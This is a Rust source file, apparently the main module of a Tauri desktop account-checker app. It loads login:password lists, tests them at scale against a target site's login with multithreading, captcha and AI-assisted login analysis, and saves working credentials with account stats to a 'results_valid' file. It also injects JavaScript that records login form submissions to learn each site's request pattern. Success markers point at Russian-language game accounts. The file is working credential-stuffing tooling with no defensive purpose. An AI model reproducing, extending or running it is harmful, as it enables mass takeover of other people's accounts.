mod models;
mod database;
mod session;
mod inspector;
mod runner;
mod captcha;
mod importer;
mod turbo_ai;

use tauri::Manager;
use database::Db;
use session::SessionManager;

use tauri::State;
use crate::models::{SiteProfile, AccountProfile};
use inspector::Inspector;
use runner::Runner;
use turbo_ai::TurboAI;
use std::sync::Arc;

#[tauri::command]
async fn smart_load_profile(url: String, db: State<'_, Arc<database::Db>>) -> Result<Option<SiteProfile>, String> {
    // Extract domain from URL
    let domain = url.replace("https://", "").replace("http://", "").split('/').next().unwrap_or("").to_string();
    
    sqlx::query_as::<_, SiteProfile>("SELECT * FROM sites WHERE url LIKE ?")
        .bind(format!("%{}%", domain))
        .fetch_optional(&db.pool)
        .await
        .map_err(|e| e.to_string())
}

#[tauri::command]
async fn verify_and_scan(
    app: tauri::AppHandle,
    mut url: String, 
) -> Result<inspector::CaptureResult, String> {
    use tauri::Emitter;
    
    if !url.starts_with("http://") && !url.starts_with("https://") {
        url = format!("https://{}", url);
    }

    app.emit("log-debug", format!("[Fast] Connecting to {} via HTTP...", url)).unwrap();
    
    // Using fast HTTP request (Python-style)
    let client = reqwest::Client::builder()
        .user_agent("Mozilla/5.0 (iPhone; CPU iPhone OS 14_6 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/14.0.3 Mobile/15E148 Safari/604.1")
        .build()
        .map_err(|e| e.to_string())?;

    let resp = client.get(&url).send().await.map_err(|e| format!("Connection error: {}", e))?;
    let html = resp.text().await.map_err(|e| format!("Content read error: {}", e))?;
    
    app.emit("log-debug", "[Fast] HTML received. Parsing DOM...").unwrap();
    let result = Inspector::scan(&html);
    
    app.emit("log-debug", format!("Found {} data candidate nodes.", result.nodes.len())).unwrap();
    Ok(result)
}

#[tauri::command]
async fn run_engine(
    app: tauri::AppHandle,
    url: String,
    file_path: String,
    mappings: String, // Stringified JSON
    threads: usize,
    mode: String,
    db: State<'_, Arc<database::Db>>,
    session: State<'_, SessionManager>,
    captcha_config: Option<String>,
    ai_config: Option<turbo_ai::AiConfig>,
    results_path: Option<String>
) -> Result<(), String> {
    use tauri::Emitter;
    use std::fs;
    use std::path::Path;

    // 0. Use custom path or default project-root path
    let final_results_path = results_path.unwrap_or_else(|| "../results_output/results_valid.txt".to_string());
    
    // Ensure parent directory exists
    if let Some(parent) = Path::new(&final_results_path).parent() {
        if !parent.exists() {
            let _ = fs::create_dir_all(parent);
        }
    }
    
    // 1. Resolve site ID...
    let domain = url.replace("https://", "").replace("http://", "").split('/').next().unwrap_or("").to_string();
    let site_db = sqlx::query_as::<_, SiteProfile>("SELECT * FROM sites WHERE url LIKE ?")
        .bind(format!("%{}%", domain))
        .fetch_optional(&db.pool)
        .await
        .unwrap_or(None);

    let site_id = site_db.as_ref().map(|s| s.id).unwrap_or(0);

    let site = Arc::new(SiteProfile {
        id: site_id,
        name: site_db.as_ref().map(|s| s.name.clone()).unwrap_or(url.clone()),
        url: url.clone(),
        login_url: site_db.as_ref().map(|s| s.login_url.clone()).unwrap_or("".into()),
        selectors: mappings,
        captcha_config: captcha_config.unwrap_or("{}".into()),
        login_pattern: site_db.as_ref().and_then(|s| s.login_pattern.clone()), 
        check_mode: mode.clone(),
        check_logic: site_db.as_ref().and_then(|s| s.check_logic.clone()),
    });

    // ... (rest of loading logic remains similar)
    let mapping = importer::ImportMapping {
        login_index: 0, 
        password_index: 1,
        other_indices: std::collections::HashMap::new(),
    };
    
    let imported_accounts = importer::Importer::parse_file(&file_path, ":", &mapping)
        .map_err(|e| format!("File import error: {}", e))?;

    let total_accounts = imported_accounts.len();
    let _ = app.emit("check-start", total_accounts);

    let session_inner = session.inner().clone();
    
    // Clear duplicate results cache at start of run
    {
        let mut seen_lock = session_inner.seen_results.lock().await;
        seen_lock.clear();
    }

    let (tx, mut rx) = tokio::sync::mpsc::channel::<models::CheckResult>(threads * 2);
    
    let db_pool = db.pool.clone();
    let app_handle_inner = app.clone();
    let results_path_inner = final_results_path.clone();
    
    let consumer_task = tokio::spawn(async move {
        while let Some(result) = rx.recv().await {
            // A. Record to History
            let res = sqlx::query("INSERT INTO history (site_id, account_id, login, password, status, extracted_data, timestamp) VALUES (?, ?, ?, ?, ?, ?, ?)")
                .bind(result.site_id)
                .bind(result.account_id)
                .bind(result.login.clone())
                .bind(result.password.clone())
                .bind(result.status.clone())
                .bind(result.extracted_data.clone())
                .bind(result.timestamp)
                .execute(&db_pool)
                .await;

            if let Err(e) = res {
                log::error!("[Database] Failed to save history for {}: {}", result.login, e);
            }

            // B. Emit update
            let _ = app_handle_inner.emit("check-update", result.clone());

            // C. Auto-save to TXT using the CHOSEN path
            if result.status == "Success" {
                use std::fs::OpenOptions;
                use std::io::Write;
                let line = format!("{}:{} | Stats: {}\n", result.login, result.password, result.extracted_data);
                if let Ok(mut file) = OpenOptions::new()
                    .create(true)
                    .append(true)
                    .open(&results_path_inner) 
                {
                    let _ = file.write_all(line.as_bytes());
                }
            }
        }
    });

    // 5. Launch all tasks
    let semaphore = Arc::new(tokio::sync::Semaphore::new(threads));
    let mut worker_handles = vec![];
    for (login, password) in imported_accounts {
        let site_clone = site.clone();
        let session_clone = Arc::new(session_inner.clone());
        let semaphore_clone = semaphore.clone();
        let mode_clone = mode.clone();
        let tx_clone = tx.clone();
        let ai_config_clone = ai_config.clone();
        
        let account_clone = Arc::new(AccountProfile {
            id: 0,
            site_id: 0,
            name: login.clone(),
            file_path: password, 
            delimiter: ":".into(),
            mapping: "".into(),
        });

        // Spawn actual worker logic with concurrency limit
        let handle = tokio::spawn(async move {
            let _permit = match semaphore_clone.acquire().await {
                Ok(p) => p,
                Err(_) => return,
            };
            if let Err(e) = Runner::run_check(site_clone, account_clone, session_clone, mode_clone, tx_clone, ai_config_clone).await {
                log::error!("Check failed: {}", e);
            }
        });
        worker_handles.push(handle);
    }
    
    // Close the original sender so the consumer knows when to stop
    drop(tx);
    
    // Wait for all workers to finish submitting to the channel
    for h in worker_handles {
        let _ = h.await;
    }
    
    // Wait for the consumer to finish processing the channel
    let _ = consumer_task.await;
    
    Ok(())
}

#[tauri::command]
async fn export_results(
    path: String,
    results: Vec<models::CheckResult>
) -> Result<(), String> {
    use std::fs::File;
    use std::io::Write;
    
    let mut file = File::create(path).map_err(|e| e.to_string())?;
    for res in results {
        if res.status == "Success" {
            let line = format!("{}:{} | Stats: {}\n", res.login, res.password, res.extracted_data);
            file.write_all(line.as_bytes()).map_err(|e| e.to_string())?;
        }
    }
    Ok(())
}

#[tauri::command]
async fn open_mapping_browser(
    url: String,
    session: State<'_, SessionManager>
) -> Result<(), String> {
    use headless_chrome::{Browser, LaunchOptions};
    
    let mut browser_lock = session.chrome_browser.lock().await;
    let mut tab_lock = session.chrome_tab.lock().await;

    let is_dead = if let Some(tab) = tab_lock.as_ref() {
        tab.get_content().is_err()
    } else {
        true
    };

    // Launch a new visible browser if not already open or if dead
    if is_dead {
        *browser_lock = None;
        *tab_lock = None;
        let options = LaunchOptions {
            headless: false,
            ..Default::default()
        };
        let browser = Browser::new(options).map_err(|e| e.to_string())?;
        // Use new_tab as recommended by deprecation warning
        let tab = browser.new_tab().map_err(|e| e.to_string())?;
        
        *browser_lock = Some(browser);
        *tab_lock = Some(tab);
    }

    let nav_res: Result<(), String> = if let Some(tab) = tab_lock.as_ref() {
        // Inject login capturer even in mapping browser
        let injection = r#"
            (function() {
                if (window._capturer_active) return;
                window._capturer_active = true;
                const save = (data) => {
                    const payload = { ...data, login_page_url: window.location.href, timestamp: Date.now() };
                    const json = JSON.stringify(payload);
                    window._captured_login = json;
                    try { localStorage.setItem('_captured', json); } catch(e) {}
                    console.log("!!! CAPTURED LOGIN PATTERN !!!", json);
                };
                document.addEventListener('submit', (e) => {
                    const formData = new FormData(e.target);
                    const p = new URLSearchParams();
                    for (const [k, v] of formData.entries()) { p.append(k, v); }
                    save({ url: e.target.action || window.location.href, body: p.toString(), method: e.target.method || 'POST' });
                }, true);
            })();
        "#;
        
        let _ = tab.call_method(headless_chrome::protocol::cdp::Page::AddScriptToEvaluateOnNewDocument {
            source: injection.to_string(),
            world_name: None,
            include_command_line_api: Some(false),
            run_immediately: Some(true),
        });

        // --- NEW: Background Auto-Learning Watcher ---
        let tab_clone = tab.clone();
        let db_clone = session.inner_db().clone(); // Need to ensure inner_db exists
        let app_handle = session.app_handle().clone(); // Need to ensure app_handle exists
        
        tokio::spawn(async move {
            use tauri::Emitter;
            let mut last_pattern = String::new();
            loop {
                tokio::time::sleep(tokio::time::Duration::from_secs(1)).await;
                
                // 1. Check for captured pattern in tab
                let eval_res = tab_clone.evaluate("window._captured_login || localStorage.getItem('_captured')", true);
                if let Ok(val) = eval_res {
                    if let Some(json_val) = val.value {
                        if let Ok(s) = serde_json::from_value::<String>(json_val) {
                            if !s.is_empty() && s != "null" && s != last_pattern {
                                // 2. Check for redirect/success indicator
                                let content_res = tab_clone.get_content();
                                if let Ok(content) = content_res {
                                    let c_lower = content.to_lowercase();
                                    let success_indicators = ["выход", "персонаж", "logout", "home", "/user/", "/profile/"];
                                    
                                    if success_indicators.iter().any(|&si| c_lower.contains(si)) {
                                        log::info!("[Auto-Learning] Success detected! Saving pattern automatically...");
                                        let url = tab_clone.get_url();
                                        let _ = save_site_pattern_internal(url, s.clone(), db_clone.clone()).await;
                                        last_pattern = s;
                                        let _ = app_handle.emit("log-debug", "[Auto-Learning] Login pattern saved automatically.");
                                    }
                                }
                            }
                        }
                    }
                }
                
                // Stop if tab is dead
                if tab_clone.get_content().is_err() { break; }
            }
        });

        tab.navigate_to(&url).map(|_| ()).map_err(|e| e.to_string())
    } else {
        Ok(())
    };

    if let Err(e) = nav_res {
        if e.contains("connection") || e.contains("closed") {
            *browser_lock = None;
            *tab_lock = None;
        }
        return Err(e);
    }

    Ok(())
}

#[tauri::command]
async fn capture_mapping_state(
    app: tauri::AppHandle,
    session: State<'_, SessionManager>,
    db: State<'_, Arc<database::Db>>
) -> Result<inspector::CaptureResult, String> {
    use tauri::Emitter;
    
    // 1. Find the best tab while briefly holding the locks
    let tab_to_use = {
        let browser_lock = session.chrome_browser.lock().await;
        let mut tab_lock = session.chrome_tab.lock().await;

        if let Some(browser) = browser_lock.as_ref() {
            let tabs_mutex = browser.get_tabs();
            let tabs = tabs_mutex.lock().unwrap();
            
            let best_tab = tabs.iter().find(|t| {
                let url = t.get_url();
                !url.contains("about:blank") && !url.trim().is_empty()
            });

            if let Some(bt) = best_tab {
                *tab_lock = Some(bt.clone());
            }
        }
        tab_lock.as_ref().cloned()
    };

    if let Some(tab) = tab_to_use {
        app.emit("log-debug", "Capturing live state...").unwrap();
        
        let url = tab.get_url();
        
        // 1. Auto-save pattern if found during mapping
        if let Ok(val) = tab.evaluate("window._captured_login || localStorage.getItem('_captured')", true) {
            if let Some(json_val) = val.value {
                if let Ok(s) = serde_json::from_value::<String>(json_val) {
                    if !s.is_empty() && s != "null" {
                        log::info!("[Capture] Found captured login pattern! Saving to DB...");
                        let _ = save_site_pattern_internal(url.clone(), s, db.inner().clone()).await; 
                    }
                }
            }
        }

        let html = tab.get_content().map_err(|e| e.to_string())?;
        let mut scan_result = inspector::Inspector::scan(&html);
        for n in &mut scan_result.nodes {
            n.page_url = Some(url.clone());
        }
        
        // 2. Execute script to get REAL DOM nodes
        let script = r#"
            (function() {
                const results = [];
                const seenPaths = new Set();
                const all = document.querySelectorAll('*');
                for (let el of all) {
                    const tagName = el.tagName.toLowerCase();
                    if (['script', 'style', 'noscript', 'head', 'html', 'meta', 'link'].includes(tagName)) continue;
                    const textContent = (el.innerText || el.textContent || "").trim();
                    if (textContent.length > 0 && textContent.length < 1000) {
                        let path = tagName;
                        if (el.id) path += '#' + el.id;
                        else if (el.className && typeof el.className === 'string') {
                            const cls = el.className.trim().split(/\s+/).filter(c => c && !c.includes(':')).join('.');
                            if (cls) path += '.' + cls;
                        }
                        if (!seenPaths.has(path + textContent)) {
                            seenPaths.add(path + textContent);
                            results.push({
                                tag: tagName, text: textContent,
                                html: el.outerHTML.length > 2000 ? el.outerHTML.substring(0, 2000) + '...' : el.outerHTML,
                                path: path, attr_href: el.href || null, page_url: window.location.href
                            });
                        }
                    }
                    if (results.length > 300) break;
                }
                return results;
            })()
        "#;

        let js_nodes = tab.evaluate(script, true).map_err(|e| e.to_string())?;
        let mut nodes: Vec<inspector::DomNode> = if let Some(val) = js_nodes.value {
            serde_json::from_value(val).unwrap_or_default()
        } else {
            Vec::new()
        };

        // Merge results
        for node in scan_result.nodes {
            if !nodes.iter().any(|n| n.path == node.path && n.text == node.text) {
                nodes.push(node);
            }
        }

        Ok(inspector::CaptureResult { nodes, styles: scan_result.styles })
    } else {
        Err("No active mapping browser found.".into())
    }
}


#[tauri::command]
async fn start_auto_detect(
    app: tauri::AppHandle,
    session: State<'_, SessionManager>
) -> Result<(), String> {
    use tauri::Emitter;
    
    let tab_lock = session.chrome_tab.lock().await;
    if let Some(tab) = tab_lock.as_ref() {
        let tab_clone = tab.clone();
        drop(tab_lock); // Release lock before background loop

        tokio::spawn(async move {
            loop {
                tokio::time::sleep(tokio::time::Duration::from_secs(2)).await;
                
                match tab_clone.get_content() {
                    Ok(content) => {
                        let c_lower = content.to_lowercase();
                        // Indicators of being past the login screen (Russian and English)
                        let indicators = [
                            "logout", "log out", "sign out", "exit", 
                            "выход", "выйти", "мой герой", "персонаж", 
                            "инвентарь", "анкета", "достижения", 
                            "герой", "мой профиль", "мои вещи",
                            "/user/", "/profile/", "/home/"
                        ];
                        
                        if indicators.iter().any(|&i| c_lower.contains(i)) {
                            app.emit("log-debug", "[Auto-Detect] Success indicator found!").unwrap();
                            app.emit("login-success", ()).unwrap();
                            break;
                        }
                    },
                    Err(e) => {
                        let err_msg = e.to_string();
                        if err_msg.contains("connection") || err_msg.contains("closed") {
                            log::info!("[Auto-Detect] Browser helper connection closed. Stopping background thread.");
                            break;
                        }
                    }
                }
            }
        });
        Ok(())
    } else {
        Err("Browser helper not active.".into())
    }
}

#[tauri::command]
async fn get_raw_html(session: State<'_, SessionManager>) -> Result<String, String> {
    let tab_lock = session.chrome_tab.lock().await;
    if let Some(tab) = tab_lock.as_ref() {
        tab.get_content().map_err(|e| e.to_string())
    } else {
        Err("No active browser tab found.".into())
    }
}

#[tauri::command]
async fn train_site(
    url: String,
    test_login: String,
    test_pass: String,
    session: State<'_, SessionManager>
) -> Result<String, String> {
    session.start_training(&url, &test_login, &test_pass).await.map_err(|e| e.to_string())
}

async fn save_site_pattern_internal(
    site_url: String,
    pattern: String,
    db: Arc<Db>
) -> Result<(), String> {
    let domain = site_url.replace("https://", "").replace("http://", "").split('/').next().unwrap_or("").to_string();
    
    let existing = sqlx::query("SELECT id FROM sites WHERE url LIKE ?")
        .bind(format!("%{}%", domain))
        .fetch_optional(&db.pool)
        .await
        .map_err(|e| e.to_string())?;

    if let Some(row) = existing {
        let id: i64 = sqlx::Row::get(&row, 0);
        sqlx::query("UPDATE sites SET login_pattern = ? WHERE id = ?")
            .bind(&pattern)
            .bind(id)
            .execute(&db.pool)
            .await
            .map_err(|e| e.to_string())?;
        log::info!("[Database] Pattern UPDATED for domain: {}", domain);
    } else {
        sqlx::query("INSERT INTO sites (name, url, login_url, selectors, captcha_config, login_pattern) VALUES (?, ?, ?, ?, ?, ?)")
            .bind(&domain)
            .bind(&site_url)
            .bind(&site_url)
            .bind("[]")
            .bind("{}")
            .bind(&pattern)
            .execute(&db.pool)
            .await
            .map_err(|e| e.to_string())?;
        log::info!("[Database] Pattern SAVED (New Site Created) for domain: {}", domain);
    }
    Ok(())
}

#[tauri::command]
async fn save_site_pattern(
    site_url: String,
    pattern: String,
    db: State<'_, Arc<Db>>
) -> Result<(), String> {
    save_site_pattern_internal(site_url, pattern, db.inner().clone()).await
}

#[tauri::command]
async fn get_history(db: State<'_, Arc<database::Db>>) -> Result<Vec<models::CheckResult>, String> {
    sqlx::query_as::<_, models::CheckResult>("SELECT * FROM history ORDER BY timestamp DESC")
        .fetch_all(&db.pool)
        .await
        .map_err(|e: sqlx::Error| e.to_string())
}

#[tauri::command]
async fn get_all_sites(db: State<'_, Arc<database::Db>>) -> Result<Vec<models::SiteProfile>, String> {
    db.inner().get_all_sites().await.map_err(|e| e.to_string())
}

#[tauri::command]
async fn save_site_profile(site: models::SiteProfile, db: State<'_, Arc<database::Db>>) -> Result<(), String> {
    db.inner().upsert_site(site).await.map_err(|e| e.to_string())
}

#[tauri::command]
async fn ai_discover_data(html: String, config: turbo_ai::AiConfig) -> Result<Vec<turbo_ai::DiscoveredPoint>, String> {
    let ai = TurboAI::new(config);
    ai.discover_data_points(&html).await.map_err(|e| e.to_string())
}

#[tauri::command]
async fn ai_analyze_login(html: String, config: turbo_ai::AiConfig) -> Result<serde_json::Value, String> {
    let ai = TurboAI::new(config);
    ai.analyze_login(&html).await.map_err(|e| e.to_string())
}

#[cfg_attr(mobile, tauri::mobile_entry_point)]
pub fn run() {
    env_logger::Builder::from_env(env_logger::Env::default().default_filter_or("info")).init();
    tauri::Builder::default()
        .plugin(tauri_plugin_opener::init())
        .plugin(tauri_plugin_shell::init())
        .plugin(tauri_plugin_dialog::init())
        .setup(|app| {
            let app_data_dir = app.path().app_data_dir().expect("dir");
            let db = Arc::new(tauri::async_runtime::block_on(async {
                database::Db::init(app_data_dir).await.expect("Failed to init DB")
            }));
            let mut session = SessionManager::new().expect("Failed to init Session Manager");
            session.set_context(app.app_handle().clone(), db.clone());

            app.manage(db);
            app.manage(session);
            Ok(())
        })
        .invoke_handler(tauri::generate_handler![
            smart_load_profile,
            verify_and_scan,
            run_engine,
            open_mapping_browser,
            capture_mapping_state,
            start_auto_detect,
            export_results,
            get_history,
            train_site,
            save_site_pattern,
            get_all_sites,
            save_site_profile,
            ai_discover_data,
            ai_analyze_login,
            get_raw_html
        ])
        .run(tauri::generate_context!())
        .expect("error while running tauri application");
}
